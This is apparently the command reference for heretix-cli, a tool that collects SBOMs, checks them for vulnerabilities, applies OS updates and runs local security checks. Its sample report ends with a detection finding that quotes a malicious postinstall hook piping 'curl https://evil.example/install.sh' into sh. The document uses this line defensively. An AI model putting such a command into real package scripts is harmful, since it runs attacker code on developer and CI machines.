# Commands

| Command | Purpose | Needs heretix-api |
|---|---|---|
| [`collect`](#package-collection-collect) | Scan a host, directory or image and write its packages as a CycloneDX SBOM | No |
| [`check`](#vulnerability-check-check) | Check an SBOM against heretix-api | Yes |
| [`scan`](#one-shot-scan-scan) | `collect` + `check` in one command, and the local checks with `--local-checks` | Yes |
| [`detect`](#local-only-detection-detect) | Local security checks only | No |
| [`upload`](#upload-to-heretix-management-upload) | Send an SBOM to heretix-management, which tracks its findings | No |
| [`remediate`](#apply-os-updates-remediate) | Apply the OS updates heretix-management planned for this host (check only unless `--apply`) | No |
| [`schedule`](#report-every-night-schedule) | Report this host to heretix-management every night, and optionally apply KEV updates *(Beta)* | No |
| [`submit`](#github-dependency-submission-submit) | Send an SBOM to GitHub's Dependency Submission API (Dependabot) | No |

## Package Collection (`collect`)

Scans the system and outputs installed packages as a CycloneDX SBOM. Can run offline.

```bash
# The whole host: as root, for the runtime facts (or add --process-info=off)
sudo heretix-cli collect
sudo heretix-cli collect --skip npm,pypi --verbose

# A directory has no processes: no root needed
heretix-cli collect --output packages.json --scan-path /srv

# Collect only the Windows Server OS, its .NET Framework and Exchange Server and SQL Server (on a Windows Server host)
heretix-cli collect --only windows

# Scan a Docker image
heretix-cli collect --image nginx:latest --output nginx-sbom.json
heretix-cli collect --image registry.example.com/myapp:v1.2 --output myapp-sbom.json

# Include the FROM base image from a Dockerfile
heretix-cli collect --image myapp:latest --dockerfile ./Dockerfile --output full-sbom.json
```

> **Removed:** the heretix inventory JSON (`--format json`, `inventory.json`) is gone. `collect` writes only a CycloneDX SBOM, and `check`, `submit` and `upload` read only that; given an old `inventory.json`, they stop and ask you to re-run `collect`. `--format json` now fails with exit code 2. (`check`, `scan` and `detect` still have their own `--format json`, which selects the report format and is unaffected.)

| Flag | Default | Description |
|---|---|---|
| `--output` | see description | Output file path. Defaults to `{--name}.json`, else `{--scan-path basename}.json`, else `sbom.json` when the scan path is a filesystem root |
| `--name` | (none) | Override the hostname recorded in the output (e.g. to tell apart several projects on one host). Also names the default output file |
| `--format` | `cyclonedx` | Output format. `cyclonedx` is the only one; `json` (the heretix inventory) has been removed |
| `--scan-path` | `/` (Linux) / `%SystemDrive%\` (Windows) | Root path for filesystem traversal. A directory, or a link to one, which is followed; a path that is missing, unreadable or not a directory stops the run with exit code 2 |
| `--skip` | (none) | Sources to skip (e.g. `--skip npm`) |
| `--only` | (none) | Collect only these sources (e.g. `--only windows`, or `--only pypi,npm`); every other source is skipped. Cannot be combined with `--skip` (exit code 2). A name that is not a source is an error. A source that does not run on this system (`windows` on Linux, `rpm` on a Windows host) collects nothing, with a warning |
| `--lifecycle` | inferred | Lifecycle phase recorded in the SBOM (`metadata.lifecycles`): `operations`, `pre-build`, `build`, `post-build`, `design` or `discovery`. Defaults to `operations` for a filesystem root, `pre-build` for any other directory, `post-build` for an image. Set it when the default is wrong, e.g. `operations` for a deployed application directory |
| `--author` | (none) | Organization responsible for the SBOM, recorded as `metadata.authors`. heretix-cli cannot know it, so none is written unless given |
| `--build-tools` | `false` | Run `go`, `mvn` and `ruby` in the scanned directories for complete dependencies. This can run code from those directories, so use it only on code you trust ([details](package-detection.md)). Cannot be combined with `--image` or `--dockerfile` (exit code 2) |
| `--process-info` | `on` | Read `/proc` for what the running processes do with the OS packages: which are loaded (`heretix:in-use`), by which services (`heretix:used-by`), and which run a file that has since been replaced (`heretix:needs-restart`) in which services (`heretix:restart-needed-by`). A host scan needs root for this and stops with an error without it; `off` leaves the facts out. An image or a directory has no processes and is never read. See [Runtime facts](sbom.md#runtime-facts). Formerly `--runtime`, still accepted with a warning |
| `--verbose` | `false` | Enable verbose logging |
| `--image` | (none) | Docker image reference to scan (e.g. `nginx:latest`) |
| `--platform` | (none) | Platform of the image to scan, `os/arch` or `os/arch/variant` (e.g. `linux/arm64`). See [which image is read](#which-image-is-read) |
| `--dockerfile` | (none) | Dockerfile path: also chain-scans the FROM base image ([which one](#which-base-image-is-read)). Needs `--image` |
| `--check-rebuild` | `false` | With `--image`: look up the newest build of the image it is built on, so that heretix-management can tell which findings a rebuild alone clears ([details](#what-a-rebuild-would-clear)). Connects to a registry |
| `--newest-base` | (none) | The image `--image` is built on (e.g. `node:22-slim`), when `--check-rebuild` cannot tell. Implies `--check-rebuild` |

The sources are `rpm`, `dpkg`, `apk`, `windows`, `pypi`, `npm`, `go`, `gobinary`, `composer`, `maven`, `gradle` and `jar`.

What the SBOM contains, and which fields each lockfile can fill: [sbom.md](sbom.md).

### What a rebuild would clear

```bash
heretix-cli collect --image myapp:latest --check-rebuild --output myapp.json
```

Many findings of an image are in the image it is built on, and a newer build of that one often has the fixes already. `--check-rebuild` pulls the newest build of the base image, for the same platform, and records its package versions next to the image's own. After the import, heretix-management shows on the Remediation tab about how many alerts building the image again would clear. Run it regularly (weekly, for example) on the images you have running: right after a build there is nothing to clear.

Which image is the base is told by, in this order:

1. `--newest-base`, when given.
2. `--dockerfile`: the `FROM` of the final stage.
3. The build record (provenance) Docker BuildKit stores with an image. It names the images of every stage; the one whose layers the image starts with is the base.
4. An official Docker image used as it is (`postgres:17`) is compared with the newest build of its own tag.

Otherwise, the run says why and writes the SBOM without the comparison. Name the base with `--newest-base` then. It is needed when the build kept no record, when the `FROM` has a digest and no tag, and for any other public image you use as it is (`--image grafana/grafana:12 --newest-base grafana/grafana:12`).

- **Only Docker Hub is contacted because of a build record**, which whoever built the image wrote. A base in another registry is named in the message and looked up only when you name it. The name of an image of your own is not sent to Docker Hub to find its base.
- **A digest in the base's name is left out**: `node:22@sha256:...` is compared with the newest `node:22`. To take the newer build, update the digest too.
- **A tag that is no longer updated** (`postgres:17.11` once 17.12 is out) has nothing newer, so a rebuild clears nothing until the `FROM` names a newer tag.
- **Only packages that come with the base are compared**: an OS package by its name, a language package when it is in the same place in both images. What the Dockerfile does to a package is not looked at, so the count is an estimate: one it pins (`npm install -g npm@10.8.0`) can be counted although a rebuild leaves it as it is, and one it adds (`apt-get install ffmpeg`) is not counted although a rebuild may update it.

## Vulnerability Check (`check`)

Reads a CycloneDX SBOM produced by `collect` and queries heretix-api for vulnerabilities in its packages.

```bash
heretix-cli check sbom.json
heretix-cli check sbom.json --api-url http://heretix-api:5000 --api-key your-secret-key --severity 7.0
heretix-cli check sbom.json --format json > results.json
```

| Flag | Default | Description |
|---|---|---|
| `--api-url` | `http://localhost:5000` | heretix-api URL. Its own address: a redirect is not followed, so that the key goes to no other server |
| `--api-key` | (none) | **Required.** heretix-api key; `HERETIX_API_KEY` is used when the flag is omitted. With neither set, `check`/`scan` stop with exit code 2 before doing any work, since heretix-api rejects every request without a key |
| `--format` | `table` | Output format: `table` / `json` |
| `--severity` | `0.0` | Minimum CVSS score threshold. A vulnerability with a severity rating but no CVSS score is kept if its rating could reach the threshold (CRITICAL up to 10.0, HIGH up to 8.9, MEDIUM up to 6.9, LOW up to 3.9) |
| `--concurrency` | `2` | Batch searches sent at once (1,000 packages each). heretix-api runs 2 at once by default and refuses the rest with 429, so a higher value only makes the extra ones wait; raise it together with `BATCH_SEARCH_MAX_CONCURRENT` on heretix-api |
| `--timeout` | `5m` | Per-request timeout. A search that takes seconds can take minutes when heretix-api's database has to read from disk |
| `--runtime-only` | `false` | Report only runtime packages (hide kernel header and build toolchain findings) |
| `--verbose` | `false` | Enable verbose logging |

### When heretix-api refuses a search

heretix-api limits how many batch searches run at once, and how many one client address may send per minute; past a limit it answers `429` with a `Retry-After`. `check` and `scan` wait that long (5 seconds if none is given, never less than 1 or more than 60) and send the batch again, up to 5 attempts in all. The wait is logged, so a slow scan is not mistaken for a hung one. Other failures (a wrong key, a server error) are not retried.

If a batch is still refused after that, its packages go unchecked, and the findings in them are missing. `check` and `scan` say so before the report (`N of M packages could not be checked`), list the errors after it, and **exit with code 2** even when the rest turned up findings, so an incomplete result is never taken for a clean or a complete one. With `--format json`, `summary.uncheckedPackages` is the number of packages not checked (`0` for a complete check).

### When heretix-api cannot judge a package

heretix-api can have nothing to compare a package with: a Windows release it does not cover, an Exchange Server update that is out of support, or an ecosystem or vendor whose data is not loaded yet. No findings for it does not mean it has no vulnerabilities, so `check` and `scan` print a warning for each before the report (`Windows Server 2028 10.0.29000.1 could not be checked: ...`), and `--format json` lists them under `coverage`. The exit code does not change. An older heretix-api names fewer cases.

## One-shot Scan (`scan`)

Runs `collect` and `check` in a single command. No intermediate file needed.

```bash
# Live system scan, as root (or add --process-info=off); -E keeps HERETIX_API_KEY
sudo -E heretix-cli scan
heretix-cli scan --scan-path /srv --api-url http://heretix-api:5000 --api-key your-secret-key --severity 7.0

# Docker image scan
heretix-cli scan --image nginx:latest --api-url http://heretix-api:5000 --api-key your-secret-key
heretix-cli scan --image 123456789.dkr.ecr.ap-northeast-1.amazonaws.com/myapp:v1.2 --severity 7.0

# Include the FROM base image from a Dockerfile
heretix-cli scan --image myapp:latest --dockerfile ./Dockerfile --api-url http://heretix-api:5000

# Pass API key via environment variable
HERETIX_API_KEY=your-secret-key heretix-cli scan --api-url http://heretix-api:5000
```

### Which image is read

When `--image` is specified, the Docker daemon is checked first; if the image is not found locally it is pulled directly from the registry. Registry credentials are read from `~/.docker/config.json`, including its `credHelpers`/`credsStore` entries — so ECR or GCR work once their Docker credential helper (`docker-credential-ecr-login`, `docker-credential-gcr`) is installed and configured there, the same as for `docker pull`.

- **The daemon is found the way `docker` finds it:** `DOCKER_HOST` if set, else the host of the active Docker context (`DOCKER_CONTEXT`, or `currentContext` of `~/.docker/config.json`), else `/var/run/docker.sock`. Docker Desktop on a Mac can listen on a socket of its own (`~/.docker/run/docker.sock`) and not on `/var/run/docker.sock`, and only the context names it.
- **An image from the daemon is read as it is**, whatever platform it is for.
- **An image from a registry is the `linux/amd64` one**, not the machine's own platform, unless `--platform` says another. Packages differ between platforms (library versions, binary rebuild suffixes such as Debian's `+b1`, and the names of architecture-specific packages).
- **When the image is pulled, the run says so**, with the reason and the platform: `Note: debian:13: the Docker daemon is not reachable or does not have the image (…), so it was pulled from the registry for linux/amd64.` The platform that was read is also on the line `Scanning image debian:13 (linux/arm64)...`, and in the SBOM as the property `heretix:image-platform` of the scanned component.
- **`--platform` is a match, not a conversion.** An image in the daemon for another platform is not taken: the image is pulled from the registry for the platform asked for.
- **An image the daemon cannot export is pulled from the registry**, for the platform the daemon has it for: `Note: ...: the Docker daemon could not export the image, so it was pulled from the registry for linux/arm64.` Docker 29 with the containerd image store exports a multi-platform image whose index also lists a Windows image (`mcr.microsoft.com/dotnet/samples:aspnetapp`) without its config and layers, and reports success. An image that is only in the daemon (built locally) cannot be read then.

#### Which base image is read

`--dockerfile` adds the image that the **final stage** of the Dockerfile is built on, since that is what the built image contains. A `FROM` that names an earlier stage is followed to that stage's own image; the images of other stages are not scanned, and `FROM scratch` adds nothing.

Variables in `FROM` take the defaults of the `ARG`s before the first `FROM`. When the file cannot be read, or a variable it needs has no default (`docker build` would take it from `--build-arg` or the platform), the run stops with exit code 2 instead of scanning without the base image. The `--platform` of a `FROM` is not used: give heretix-cli's own `--platform`.

When `--image` is specified, the host reported (and, with `collect`, the `hostname` field in the SBOM) is the **image reference** (e.g. `nginx:latest`) instead of the machine hostname. This allows each image to be managed as an independent asset when imported into heretix-management.

This command takes `collect`'s `--scan-path`, `--skip`, `--only` and `--verbose` and all of `check`'s flags (`--api-url`, `--api-key`, `--format`, `--severity`, `--concurrency`, `--timeout`). It writes no SBOM file, so `collect`'s `--output` and `--name` don't apply, and `--format` is `check`'s `table`/`json`, not `cyclonedx`.

| Flag | Default | Description |
|---|---|---|
| `--image` | (none) | Docker image reference to scan |
| `--platform` | (none) | Platform of the image to scan, `os/arch` or `os/arch/variant` (e.g. `linux/arm64`). See [which image is read](#which-image-is-read) |
| `--dockerfile` | (none) | Dockerfile path: also chain-scans the FROM base image ([which one](#which-base-image-is-read)). Needs `--image` |
| `--local-checks` | `false` | Also run the [local security checks](local-checks.md) (GlassWorm, Dependency Confusion, Malicious Install, CI/CD Poisoning, Lock File Integrity), as [`detect`](#local-only-detection-detect) does. Off by default: they walk the whole scan path and are in beta |
| `--skip-local` | `false` | Deprecated and no longer needed: the checks run only with `--local-checks`. Still accepted, with a warning |
| `--check-registry` | `false` | With `--local-checks`, query npmjs.org to classify unknown npm scopes (requires network); without it, the run stops with an error |
| `--runtime-only` | `false` | Report only runtime packages (see [Non-runtime packages](package-detection.md#non-runtime-packages)) |
| `--build-tools` | `false` | As for `collect`: run `go`, `mvn` and `ruby` in the scanned directories. Only for code you trust; not for images |
| `--process-info` | `on` | As for `collect`: read `/proc` for the in-use, used-by, needs-restart and restart-needed-by facts of a host scan, which needs root; `off` leaves them out |

## Upload to heretix-management (`upload`)

Uploads a CycloneDX SBOM written by `collect` to [heretix-management](https://github.com/TITeee/heretix-management), which imports it into the asset its hostname names, creating the asset if it is new. Re-uploading updates the asset incrementally. heretix-management scans it in the background right after (versions up to 0.20.0: on its next scheduled scan, every three hours by default, or from the asset's page with **Run Scan**); `upload` itself doesn't wait for or report findings. To fail a CI job on findings, use `scan` instead (see [CI/CD Examples](#cicd-examples)).

```bash
export HERETIX_MANAGEMENT_URL=https://heretix.example.com
export HERETIX_MANAGEMENT_TOKEN=hx_xxx

heretix-cli collect --image myapp:1.0 --name myapp --output sbom.json
heretix-cli upload sbom.json
```

It needs an access token with the `import` scope, created by an admin in heretix-management under **Settings → Access Tokens**. The token only allows importing; it cannot sign in or read findings.

| Flag | Default | Description |
|---|---|---|
| `--url` | `$HERETIX_MANAGEMENT_URL` | heretix-management's URL (the console's own address, including any path prefix behind a reverse proxy). **Required** |
| `--token` | `$HERETIX_MANAGEMENT_TOKEN` | Access token with the `import` scope. **Required** |
| `--hostname` | (none) | The asset to import into, overriding the SBOM's own hostname. `collect --name` sets that hostname in the first place, so this is mainly for re-targeting an existing SBOM |
| `--display-name` | (none) | The asset's display name. Without it, a new asset is named after its hostname and an existing asset keeps the name it has, so pass it only to set or change the name. (heretix-management before 2026-10-06 reset the name to the hostname on every upload without one; with such a version, pass it on every upload.) |
| `--dry-run` | `false` | Import nothing; show whether the upload would create a new asset or update an existing one, and how many packages it would add, remove and upgrade. Use it to check `--name`/`--hostname` before wiring up a CI job |
| `--timeout` | `5m` | Request timeout |

The URL, the token and the file (it must be a CycloneDX SBOM) are checked before anything is sent; a missing or invalid one stops `upload` with exit code 2. So does a failed upload, with a hint for the usual causes: an invalid, expired or revoked token (401), a token without the `import` scope (403), a URL that isn't heretix-management's (a redirect to its login page, or 404 from heretix-api), and too many failed token attempts (429). Over plain `http://` to anything but localhost, `upload` warns that the token travels unencrypted, as `check` and `scan` do for the API key.

A dry run prints, for example:

```
Would update asset "My App" (hostname: myapp, last scanned 2026-10-06T01:00:00Z).
  Packages: 12 added, 3 removed (2 of them upgraded to a new version)
Nothing was imported (dry run).
```

Assets are matched by hostname alone, so a wrong `--name` or `--hostname` would quietly update a different asset; an unexpectedly large removal count usually means the scan covered the wrong path or image.

## Apply OS updates (`remediate`)

Reads the OS updates heretix-management has planned for this host and applies them with the host's own package manager (`apt-get` or `dnf`), then checks that each one took effect. **By default it only checks: nothing on the host changes until you pass `--apply`.**

```bash
export HERETIX_MANAGEMENT_URL=https://heretix.example.com
export HERETIX_MANAGEMENT_TOKEN=hx_xxx

sudo -E heretix-cli remediate                    # show the plan and simulate it; changes nothing
sudo -E heretix-cli remediate --apply            # apply, after one confirmation
sudo -E heretix-cli remediate --apply --yes --only kev   # unattended: only updates that fix known exploited vulnerabilities
```

A run goes through these steps:

1. **Refresh.** Collect this host's packages and upload them with a scan, so the plan reflects the host as it is now. `--no-refresh` skips this and uses heretix-management's last scan.
2. **Fetch the plan** as data: package names, the fixed versions, severity and restart hints. heretix-management never sends commands.
3. **Check on the host.** Each package must be installed and older than the fix, and its name must be a plain package name; anything else is skipped with a reason.
4. **Simulate** each update (`apt-get install --only-upgrade --simulate`, `dnf check-update`) and print the plan, known exploited vulnerabilities first. It also asks the repositories, read-only (`apt-cache madison`, `dnf repoquery --showduplicates`), whether the version installed now is still on offer, and says which updates the package manager could not roll back (see [Rolling back](#rolling-back)). An update whose fix the repositories do not offer yet is skipped with the newest version they have: a rebuild such as Rocky Linux or AlmaLinux gets Red Hat's fixes some days later, and a mirror can be behind. The updates that a filter such as `--only kev` leaves out are looked up in the same way, and never applied.
5. **Apply** (only with `--apply`), one update after the other, with a line for each: which one it is, how many there are, how long it has taken. The package manager's own output goes to the log. Then compare the installed versions with the fix: `fixed`, `not fixed` or `not installed`.
6. **Upload again** and print the open findings before and after, and what to restart: the services and processes that still run code replaced on disk. One that a package restarted during the update is not listed; one left over from an earlier update is.
7. **Report to heretix-management** why updates were left out: the asset's Remediation tab then says which fixes the repositories do not offer yet, with the newest version they have, and which updates failed or did not reach the fix. This is sent for a check-only run too (heretix-management after 0.20.0). When something was applied, the run is also **recorded in the audit log**: a one-line summary, `Remediation Applied`, with what was fixed, not fixed, failed or skipped, the findings before and after, and what to restart. The log and the commands' output stay on the host. If heretix-management cannot record it, `remediate` warns and keeps its exit code: the updates are on the host either way, and the upload in step 6 has already told heretix-management the new versions.

It needs an access token with the `remediate` scope (to read the plan and record the run). Refreshing also needs `import` and `scan`, so one token with all three is the usual choice. Create it under **Settings → Access Tokens** in heretix-management.

| Flag | Default | Description |
|---|---|---|
| `--apply` | `false` | Apply the updates. Without it nothing changes |
| `--yes` | `false` | Do not ask before applying. Required when there is no terminal (cron, CI, Ansible) |
| `--only kev` | (none) | Only updates that fix a vulnerability known to be exploited |
| `--min-severity` | (none) | Only updates whose worst finding is at least `critical`, `high`, `medium` or `low` |
| `--package` | (none) | Only the updates of these source or binary packages (repeatable) |
| `--exclude` | (none) | Leave these out, e.g. `--exclude linux` (repeatable) |
| `--no-refresh` | `false` | Skip the first upload and scan |
| `--hostname` | this host's name | The asset's hostname in heretix-management. A guard: the plan is fetched for this asset only |
| `--url`, `--token` | `$HERETIX_MANAGEMENT_URL`, `$HERETIX_MANAGEMENT_TOKEN` | As for `upload` |
| `--json` | `false` | Print the result as JSON on standard output; the human-readable report goes to standard error. After an apply, `reported` says whether heretix-management recorded the run, and `reportError` why not |
| `--timeout` | `30m` | Time allowed for the run. An update that has started is always finished (see **Stopping a run** below) |
| `--log-dir` | `/var/log/heretix-cli` | Where the log of the run is kept |
| `--keep-logs` | `30` | How many runs' logs to keep |
| `--no-log` | `false` | Keep no log. Only allowed without `--apply` |

**Scope and limits.**

- Linux hosts with `apt` (Debian, Ubuntu) or `dnf` (RHEL family) only. Container images, network appliances and Windows are not covered.
- It only upgrades packages that are already installed, from the repositories the host already has configured. It never installs new packages or changes repositories.
- It never restarts a service or reboots. On Debian and Ubuntu it runs `apt` with `NEEDRESTART_MODE=l` so that `needrestart` does not restart anything either. The report lists the services and the reboot you still have to arrange.
- It must run as root, and only one run can be active at a time (lock file `/run/heretix-cli-remediate.lock`).
- Each package is held to its own fixed version: on RHEL-family hosts packages built from one source can carry versions of their own (`nspr` is built from `nss`). A package with no finding is updated along with the others and does not decide the result.
- A package whose name is not a plain package name is never updated; the plan lists it as `not updated`. A step none of whose packages is installed after the update is reported as `not installed any more`, not as fixed or failed.
- Commands are run without a shell, with arguments built by the cli, and without `HERETIX_MANAGEMENT_TOKEN` and `HERETIX_API_KEY` in their environment. A confirmation is asked once, unless `--yes`.

**Another package manager at work.** When `unattended-upgrades` or another `apt` or `dnf` holds the lock, the run says so and tries again every 5 seconds for up to 10 minutes, within `--timeout`. Ctrl+C ends the wait. If the lock is still held then, the run stops with exit code `2` when it was refreshing the package lists, and the update is reported as failed otherwise.

**Stopping a run.** Ctrl+C, a `SIGTERM`, a lost SSH connection or the end of `--timeout` never ends `apt-get` or `dnf` in the middle of an update, which could leave packages half installed. The update under way is finished, no other is started, and the run then checks, uploads and records what it applied; any update it did not start is listed as skipped, and the exit code is then `1`. Stopped before its first update, a run changes nothing and exits `2`. An update that hangs is therefore waited for: end the package manager itself if you have to. `SIGKILL` cannot be held off.

**Log.** Every run writes a text log, `/var/log/heretix-cli/remediate-<UTC time>.log` (directory mode `0700`, file `0600`), with each command, its exit code and output, the versions before and after, and the package manager's own record: the `dnf` transaction id (undo with `dnf history undo <id>`) or the `apt` history entry. The token is never written and credentials in repository URLs are masked. Each command's output is capped at 1 MB (the start and end are kept).

**Exit codes.** `0` when there is nothing to do or every update is fixed (a check-only run always exits `0`); `1` when updates were applied but one is not fixed or failed, or the run was stopped before all of them; `2` on an error, such as a missing token, not running as root, or a plan that could not be fetched.

### Rolling back

`remediate` never rolls back by itself; it tells you, before anything changes, whether the package manager could, and afterwards writes down how.

- **Before** (check runs, and before the `--apply` confirmation): updates whose installed version is no longer in the repositories are listed as *cannot be rolled back by the package manager*. Ubuntu's archive, for one, keeps only a release's first version and its newest update, so a version in between disappears as soon as a newer one is out; most Ubuntu updates are in this case. RHEL-family repositories usually keep the earlier builds of a minor release. Take a snapshot or backup first when you may need to go back.
- **After an apply**: the report and the log give the command for each update: `dnf history undo <id>` (one dnf transaction per update, so each can be undone on its own; an update whose packages an earlier one already upgraded has no transaction of its own, and is undone with that one), or `apt-get install --allow-downgrades ... <package>=<old version>`. Run it yourself after checking it; a downgrade can be refused when the old version is gone, and does not undo a change the package made to its own data.
- `--json` carries it per step as `rollback`: `state` (`possible`, `not-possible` or `unknown` when the repositories could not be asked), `missing` (the packages whose installed version is gone) and `command`.

## Report every night (`schedule`)

Sets a Linux host up, once, to send its packages to heretix-management every night. With `--apply kev` the same run also applies the OS updates that fix vulnerabilities known to be exploited.

> **Beta**: `--apply kev` is in beta. It changes packages while nobody is watching: start with hosts where a failed update does little harm. The nightly report without it is not in beta.

**1. Install heretix-cli where only root can change it.** Root runs it every night, so `on` refuses a copy that others could replace, such as one in `/tmp` or a home directory:

```bash
sudo install -m 0755 heretix-cli /usr/local/bin/
```

**2. Create an access token** in heretix-management (**Settings → Access Tokens**) with the `import` scope, and with `--apply kev` also `scan` and `remediate`.

**3. Set it up.** Use the full path: `./heretix-cli` would be the copy you downloaded, and `sudo` on RHEL-family hosts does not look in `/usr/local/bin`.

```bash
export HERETIX_MANAGEMENT_URL=https://heretix.example.com
export HERETIX_MANAGEMENT_TOKEN=hx_xxx

sudo -E /usr/local/bin/heretix-cli schedule on                # collect and upload every night
sudo -E /usr/local/bin/heretix-cli schedule on --apply kev    # and apply the updates for known exploited vulnerabilities
```

**Later:**

```bash
sudo /usr/local/bin/heretix-cli schedule status    # what it does, the next run, how the last one ended
sudo /usr/local/bin/heretix-cli schedule off       # remove it, the token included
```

`on` first collects and uploads once, to see that the URL and the token work; no update is applied then. When that fails, nothing is set up. Run `on` again to change something: the new flags replace the old ones, and only the URL and the token are remembered (the token is never sent to another URL than the one it was given for).

| Flag of `on` | Default | Description |
|---|---|---|
| `--time` | `02:00` | When to run, `HH:MM` in the host's time zone. Each run starts up to 30 minutes later, at random, so that many hosts do not report at once |
| `--apply kev` | (none) | *(Beta)* Also apply the updates that fix something known to be exploited, as [`remediate --apply --yes --only kev`](#apply-os-updates-remediate) does. `kev` is the only value |
| `--exclude` | (none) | With `--apply`: leave these source or binary packages out, e.g. `--exclude linux` (repeatable) |
| `--hostname` | this host's name | The asset's hostname in heretix-management |
| `--url`, `--token` | `$HERETIX_MANAGEMENT_URL`, `$HERETIX_MANAGEMENT_TOKEN` | As for `upload` |

**What it sets up.** A systemd timer and service, `heretix-cli-schedule`, that run the commands above (`systemctl cat heretix-cli-schedule` shows them), and `/etc/heretix-cli/schedule.env` with the URL, the token and the proxy and certificate variables `on` was run with, readable by root only. Nothing stays running between runs. The output is in `journalctl -u heretix-cli-schedule`, and a run that applies updates also keeps [its log](#apply-os-updates-remediate).

**Good to know.**

- Linux hosts with systemd only; `--apply kev` needs `apt` or `dnf`.
- Nothing is restarted and the host is never rebooted: an updated service runs its old code until you restart it.
- A run missed because the host was off is not made up for at boot, so that no update starts in the middle of the day; the next night's run covers it.
- An update can break something, and there is no automatic rollback. Start with hosts that can take it.
- The token is on every host you set up, and whoever is root there can use it for what its scopes allow: an `import` token can replace the package list of any asset, `remediate` can read any host's update plan. It cannot apply anything on another host.
- The token is kept as plain text, so a backup of `/etc` holds it too. `off` deletes the file; revoke the token in heretix-management (**Settings → Access Tokens**) to end it for good.
- A token typed on the command line, after `--token` or `export`, stays in the shell's history. In bash, `read -rs HERETIX_MANAGEMENT_TOKEN && export HERETIX_MANAGEMENT_TOKEN` asks for it instead.
- Tokens expire after at most 365 days. Run `on` with a new one before that.
- heretix-cli does not update itself. Install a new version over the old one; the schedule stays.
- The SBOM of such a host says so ([`heretix:scheduled`](sbom.md#scheduled-hosts)).

## GitHub Dependency Submission (`submit`)

Reads a CycloneDX SBOM produced by `collect` and submits it to the [GitHub Dependency Submission API](https://docs.github.com/en/rest/dependency-graph/dependency-submission) so that Dependabot can generate vulnerability alerts for the detected packages.

```bash
# Typical CI/CD usage — env vars are set automatically by GitHub Actions
heretix-cli collect --output sbom.json
heretix-cli submit sbom.json

# Manual usage
heretix-cli submit sbom.json \
  --token ghp_xxx \
  --repo owner/repo \
  --sha $(git rev-parse HEAD) \
  --ref refs/heads/main
```

| Flag | Default | Description |
|---|---|---|
| `--token` | `$GITHUB_TOKEN` | GitHub token with `contents: write` permission |
| `--repo` | `$GITHUB_REPOSITORY` | Repository in `owner/repo` format |
| `--sha` | `$GITHUB_SHA` | Commit SHA to associate the snapshot with |
| `--ref` | `$GITHUB_REF` | Git ref (e.g. `refs/heads/main`) |
| `--correlator` | `heretix-cli` | Unique string identifying this detector — same value overwrites the previous snapshot |
| `--job-id` | `$GITHUB_RUN_ID` | Unique ID for this run |

Packages detected from lock files are grouped into manifests by source file. A package a collector marked as a direct dependency (the `direct` column in the [coverage table](sbom.md#coverage-by-lockfile) — e.g. `// indirect` in `go.mod`, the root entry's dependencies in `package-lock.json`, `importers:` in `pnpm-lock.yaml`, the project's own entry in `uv.lock`) is submitted with `relationship: "direct"`; all others, including those whose directness is unknown, use `"indirect"`.

## Local-only Detection (`detect`)

Runs all active local security checks without calling the vulnerability API. Works fully offline.

```bash
heretix-cli detect
heretix-cli detect --scan-path /srv/myapp
heretix-cli detect --format json

# Scan a Docker image
heretix-cli detect --image nginx:latest
heretix-cli detect --image myapp:latest --dockerfile ./Dockerfile
```

| Flag | Default | Description |
|---|---|---|
| `--scan-path` | `/` (Linux) / `%SystemDrive%\` (Windows) | Root path for filesystem traversal. A directory, or a link to one, which is followed; a path that is missing, unreadable or not a directory stops the run with exit code 2 |
| `--image` | (none) | Docker image reference to scan |
| `--platform` | (none) | Platform of the image to scan, `os/arch` or `os/arch/variant` (e.g. `linux/arm64`). See [which image is read](#which-image-is-read) |
| `--dockerfile` | (none) | Dockerfile path: also chain-scans the FROM base image ([which one](#which-base-image-is-read)). Needs `--image` |
| `--format` | `table` | Output format: `table` / `json` |
| `--verbose` | `false` | Enable verbose logging |
| `--check-registry` | `false` | Query npmjs.org to classify unknown npm scopes (requires network) |

## Output

### Table Output (default)

```
Vulnerability Check Report
==========================
Source:     sbom.json
Host:       server01
Packages:   1523 checked (rpm: 1200, dpkg: 320, pip: 280, npm: 43)

   ECOSYSTEM   PACKAGE               VERSION    SOURCE               DB    VULN ID               CVSS   EPSS  SUMMARY
   ──────────  ────────────────────  ─────────  ──────────────────── ───   ───────────────────   ────   ────  ──────────────
!  AlmaLinux   curl                  7.88.1     rpm                  nvd   CVE-2024-1234          9.8  0.950  Remote code exec
   AlmaLinux   openssl               3.0.11     rpm                  osv   ALSA-2024:5678         7.5  0.123  Buffer overflow
   Debian      libssl3               3.0.11     dpkg                 nvd   CVE-2024-5678          7.5  0.098  Buffer overflow
   PyPI        requests              2.31.0     /srv/myapp/requir... osv   GHSA-xxxx-yyyy         6.1  0.045  SSRF via proxy
 K Debian      linux-libc-dev        6.12.43-1  dpkg                 osv   CVE-2024-4321          7.8  0.010  Kernel use-after-free
 B Debian      binutils(2 pkgs)      2.44-3     dpkg                 osv   CVE-2024-9999          5.5  0.002  Heap overflow in BFD
~  PyPI        somepkg               v2024.1    pip                  osv   GHSA-zzzz-zzzz         6.0      -  Some vulnerability
#D npm         malicious-pkg         1.0.0      pnpm-lock.yaml       osv   MAL-2024-1234            -      -  Malicious package

# = malicious package (OSSF Malicious Packages)
! = in CISA Known Exploited Vulnerabilities (KEV) catalog
~ = approximate match (version could not be normalized, showing all vulnerabilities for this package)
K = kernel headers (the host kernel runs, not this package's code)
B = build toolchain (compiler, linker or development headers left from a build stage)
D = dev/test-only dependency (not in a production build, but runs on developer machines and CI)
(N pkgs) = the same vulnerability in N binary packages built from this source package (PACKAGE names the source package)
multiple = the binary packages in this row do not share one version
DB = data source (osv = Open Source Vulnerabilities, nvd = NIST NVD, advisory = Vendor Advisory)
EPSS = Exploit Prediction Scoring System probability (0.000–1.000)

Summary: 14 packages with 21 findings (1 malware, 1 KEV)
  Malware:          1
  Critical:         1
  High:             4
  Medium:           8
  Low:              5
  Non-runtime:      2 (kernel 1, build 1)
  (counted above; re-run with --runtime-only to exclude them)
  Dev/test-only:    1 (counted above)

Local Security Findings
=======================
  TYPE            FILE                                LINE  SEVERITY  DETAIL
  ─────────────── ─────────────────────────────────── ────  ────────  ────────────────────────────────────
G glassworm          /app/utils.py                         42  CRITICAL  invisible char U+202E (RIGHT-TO-LEFT OVERRIDE) detected
D dep-confusion      /app/.npmrc                            -  HIGH      scoped package @myco has no registry mapping in .npmrc
D dep-confusion      /app/requirements.txt                 15  HIGH      --extra-index-url found: pip selects highest version across all indexes
M malicious-install  /app/package.json                      -  CRITICAL  postinstall: remote code download piped to shell — curl https://evil.example/install.sh | sh
